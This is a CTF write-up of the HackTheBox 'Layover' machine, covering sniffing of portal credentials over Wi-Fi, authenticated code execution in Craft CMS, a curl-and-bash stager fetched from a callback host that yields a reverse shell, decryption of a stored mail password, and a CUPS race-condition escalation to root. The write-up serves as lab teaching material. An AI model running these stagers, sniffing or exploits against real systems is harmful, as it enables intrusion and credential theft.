---
title: HackTheBox — Layover
author: NeoVirex
categories: [CTF]
tags: [CTF, HTB]
date: 2026-11-06
render_with_liquid: false
media_subpath: /images/hackthebox/hackthebox_layover
image:
  path: room.png

description: "This is my write-up for Layover. I followed the path from the RDP jumpbox to the internal Craft CMS portal, then used the portal foothold to reach `aporter` and root."
---

## Recon

I scanned `layover.htb` first. SSH and RDP were open, so I used RDP to reach `airside-ws01` and continue from the internal network.

```bash
sudo nmap -Pn -p- -T4 --open IP

22/tcp   open  ssh
3389/tcp open  ms-wbt-server
```

## Finding the Portal Login

On `airside-ws01`, I captured HTTP POST traffic from `wlan3`. The portal login was sent to `portal.international.htb` over HTTP; I redacted the captured password.

```text
10.13.37.132  portal.international.htb  /miles/login.php
username,password  jenny,[REDACTED]
```

The portal resolved to `10.13.37.10` from the workstation. My saved notes say the VPN host could not reach that internal network, so I ran the next steps from the jumpbox.

## Craft CMS Foothold

I started the saved helper from the `contractor` session. It handled the Craft CSRF token and reached the admin dashboard.

```bash
python3 layover_shell.py
```

```text
[+] CSRF token extracted; session cookies retained
[+] Login appears successful (POST HTTP 200; /admin HTTP 200)
```
### `env`

Sensitive values in this file are intentionally omitted.

```dotenv
# The application ID used to to uniquely store session and cache data, mutex locks, and more
CRAFT_APP_ID=CraftCMS--41606de1-cf7a-4fc5-8b1e-6f746d801adf

# The environment Craft is currently running in (dev, staging, production, etc.)
CRAFT_ENVIRONMENT=production

# General settings
CRAFT_SECURITY_KEY=[REDACTED]
CRAFT_DEV_MODE=false
CRAFT_ALLOW_ADMIN_CHANGES=false
CRAFT_DISALLOW_ROBOTS=true

CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=[REDACTED]
CRAFT_DB_TABLE_PREFIX=

PRIMARY_SITE_URL=http://portal.international.htb/
CRAFT_ENABLE_TWIG_SANDBOX=true
```

### `forrootto`

```text
ost -e http.request.uri -e urlencoded-form.key -e urlencoded-form.value
ip link set wlan3 down && iw dev wlan3 set type monitor && ip link set wlan3 up && iw dev wlan3 set channel 6 && timeout 180 tshark -i wlan3 -Y 'http.request.method == "POST"' -T fields -e ip.src -e http.host -e http.request.uri -e urlencoded-form.key -e urlencoded-form.value
Running as user "root" and group "root". This could be dangerous.
Capturing on 'wlan3'

getent hosts portal.international.htb
5 packets captured
10.13.37.132	portal.international.htb	/miles/login.php	username,password	[REDACTED]
10.13.37.132	portal.international.htb	/miles/login.php	username,password	[REDACTED]
10.13.37.132	portal.international.htb	/miles/login.php	username,password	[REDACTED]
10.13.37.132	portal.international.htb	/miles/login.php	username,password	[REDACTED]
10.13.37.132	portal.international.htb	/miles/login.php	username,password	[REDACTED]
root@airside-ws01:~# 
root@airside-ws01:~# getent hosts portal.international.htb
10.13.37.10     portal.international.htb
root@airside-ws01:~# 
```

### `full-ports.txt`

```text
# Nmap 7.99 scan initiated Thu Oct  8 21:13:09 2026 as: /usr/lib/nmap/nmap -Pn -p- -T4 --open -oN full-ports.txt 10.129.247.82
Nmap scan report for layover.htb (10.129.247.82)
Host is up (0.43s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
3389/tcp open  ms-wbt-server

# Nmap done at Thu Oct  8 21:14:54 2026 -- 1 IP address (1 host up) scanned in 105.70 seconds
```

### `id`

Sensitive values in this file are intentionally omitted.

```text
-----BEGIN OPENSSH PRIVATE KEY-----
[REDACTED]
[REDACTED]
[REDACTED]
[REDACTED]
[REDACTED]
-----END OPENSSH PRIVATE KEY-----
```

The helper used the authenticated `element-search/search` action to inject a Yii2 `AttributeTypecastBehavior` and reach `ConsoleProcessus::execute`. Its command ran through `escapeshellcmd()`, so I used single commands and callbacks to retrieve output.

## Staging the Shell

A direct reverse-shell command did not fit through that command filter. I used the helper’s two-step stager: download a shell script with `curl`, then run it with `bash`.

```bash
curl --output /tmp/.layover-stager http://<CALLBACK_IP>:8080/stager.sh
bash /tmp/.layover-stager
```

The first trigger returned HTTP 500, but the callback confirmed the stager download. The second trigger connected back from the portal as `www-data`:

```text
[+] GOT SHELL: connection from 10.13.37.10
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

I upgraded the shell to a PTY with Python. The helper also contains fallback stagers, but the saved session shows the Bash stager working.

## From `www-data` to `aporter`

I first checked the wrong path, `/var/www/portal/env`; the actual configuration was `/var/www/portal/.env`. It contained the Craft security key and database settings, while the mail-relay password was encrypted in `htbairways_settings`.

I used Craft’s own `decryptByKey()` routine on the target, then used the recovered mail account to reach `aporter`. The password is omitted. The saved session confirms an `aporter@portal` shell, but it does not show the `cat user.txt` output, so I have not included a user-flag value.

## CUPS Privilege Escalation

From `aporter`, the saved session ran `root.py` against CUPS 2.4.16. The first race attempt failed; the second confirmed root. I kept only the useful lines and redacted the flag.

```text
[+] Captured the localhost CUPS token
[-] Not root yet; retrying race.
[+] Root access confirmed:
uid=0(root) gid=0(root) groups=0(root)
[+] /root/root.txt: [REDACTED]
```

The local PoCs describe the CUPS token and `file://` printer path. The transcript calls the executed file `root.py`, so I cannot confirm which local PoC copy was transferred to the target.
### `layover_shell_mysql`

```text
contractor@airside-ws01:~$ wget 10.10.16.118/layover_shell.py
--2026-10-15 01:55:23--  http://10.10.16.118/layover_shell.py
Connecting to 10.10.16.118:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 25148 (25K) [text/x-python]
Saving to: ‘layover_shell.py’

layover_shell.py    100%[===================>]  24.56K  56.7KB/s    in 0.4s    

2026-10-15 01:55:24 (56.7 KB/s) - ‘layover_shell.py’ saved [25148/25148]

contractor@airside-ws01:~$ python3 layover_shell.py 
HTB Layover Phase 2/3 helper
[*] Portal: http://portal.international.htb | callback: 10.13.37.131:8080 | shell port: 4444
[*] Output directory: /tmp/layover-phase23
[+] Callback + stager server listening on 0.0.0.0:8080
[*] GET http://portal.international.htb/admin/login
[+] CSRF token extracted; session cookies retained
[+] Login appears successful (POST HTTP 200; /admin HTTP 200, final URL http://portal.international.htb/admin/dashboard)

HTB Layover shell mode
[*] Portal: http://portal.international.htb | callback: 10.13.37.131:8080 | shell: 0.0.0.0:4444
[+] Reverse-shell listener on 0.0.0.0:4444
[*] Blind trigger: curl --silent --show-error --output /tmp/.layover-stager http://10.13.37.131:8080/stager.sh
[+] stager served: GET /stager.sh (117 bytes)
    trigger HTTP 500: curl --silent --show-error --output /tmp/.layover-stager http://10.13.37.131:8080/stager.sh
[*] Blind trigger: bash /tmp/.layover-stager
[+] GOT SHELL: connection from 10.13.37.10:33856
[*] Probing remote identity...
bash: cannot set terminal process group (294): Inappropriate ioctl for device
bash: no job control in this shell
www-data@portal:~/portal/web$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@portal:~/portal/web$ 
[*] Upgrading shell to full TTY (python3 pty.spawn)...
[*] Interactive shell. Ctrl-C goes to the target. Exit with 'exit' or Ctrl-D.
                                                                             python3 -c 'import pty; pty.spawn("/bin/bash")'
                                            www-data@portal:~/portal/web$     trigger ended (TimeoutError): bash /tmp/.layover-stager

www-data@portal:~/portal/web$ ls
assets	     dining.html   index.html  miles
cpresources  flights.html  index.php   terminal.html
www-data@portal:~/portal/web$ su - aporter
Password: 
[REDACTED] Authentication failure
www-data@portal:~/portal/web$ cat > /tmp/dec.php <<'PHP'
> <?php
> require '/var/www/portal/vendor/autoload.php';
> $blob = base64_decode($argv[1] ?? '', true);
> $key  = $argv[2] ?? '';
> if ($blob === false || $key === '') {
>     fwrite(STDERR, "Invalid encrypted value or missing key\n");
>     exit(1);
> }
> $result = (new yii\base\Security())->decryptByKey($blob, $key);
> 
> if ($result === false) {
<tion failed: check the key and encrypted value\n");
>     exit(1); }
> echo $result, PHP_EOL;
> PHP
www-data@portal:~/portal/web$ ls
assets	     dining.html   index.html  miles
cpresources  flights.html  index.php   terminal.html
www-data@portal:~/portal/web$ cd ..
www-data@portal:~/portal$ ls
bootstrap.php  composer.lock  craft    storage	  vendor
composer.json  config	      modules  templates  web
www-data@portal:~/portal$ 
<n 's/^CRAFT_SECURITY_KEY=[REDACTED] /var/www/portal/env)"
sed: can't read /var/www/portal/env: No such file or directory
www-data@portal:~/portal$ php /tmp/dec.php 'PASTE_BASE64_VALUE_HERE' "$KEY"
Invalid encrypted value or missing key
www-data@portal:~/portal$ getent passwd aporter
aporter:x:1001:1001::/home/aporter:/bin/bash
www-data@portal:~/portal$ 
<al && ls -la .env ../.env /var/www/.env 2>/dev/null
-rw-r--r-- 1 www-data www-data 753 Aug 10 18:37 .env
www-data@portal:~/portal$ grep -n '^CRAFT_SECURITY_KEY=[REDACTED] /var/www/portal/.env
11:CRAFT_SECURITY_KEY=[REDACTED]
< 's/^CRAFT_SECURITY_KEY=[REDACTED] /var/www/portal/.env)"
<+] Security key loaded' || echo '[-] Key not found'
[+] Security key loaded
www-data@portal:~/portal$ 
<sql -h 127.0.0.1 -P 3306 -u craftuser -p craft -E \
<ERE name IN ('mailRelayUser','mailRelayPassword');"
Enter password: 
[REDACTED] 1. row ***************************
 name: mailRelayPassword
value: [REDACTED]
*************************** 2. row ***************************
 name: mailRelayUser
value: aporter
www-data@portal:~/portal$ 
aporter@portal:~$ ls
root.py  user.txt
aporter@portal:~$ python3 root.py
[*] CUPS 2.4.16 attack path; no service reset or configuration restore will be performed.
[*] Waiting for cupsd to send its Local authorization token...
[!] ipptool returned 1: 
[+] Captured the localhost CUPS token (not displaying it).
[*] Persistence-race attempt 1/12 (sudo168319)
[-] Not root yet; retrying race.
[*] Persistence-race attempt 2/12 (sudo279481)
[+] Root access confirmed:
uid=0(root) gid=0(root) groups=0(root)

[+] /root/root.txt:

[REDACTED]
aporter@portal:~$ ls

root.py  user.txt
aporter@portal:~$
```


<style>
.center img {display:block; margin:auto;}
.wrap pre{white-space: pre-wrap;}
</style>
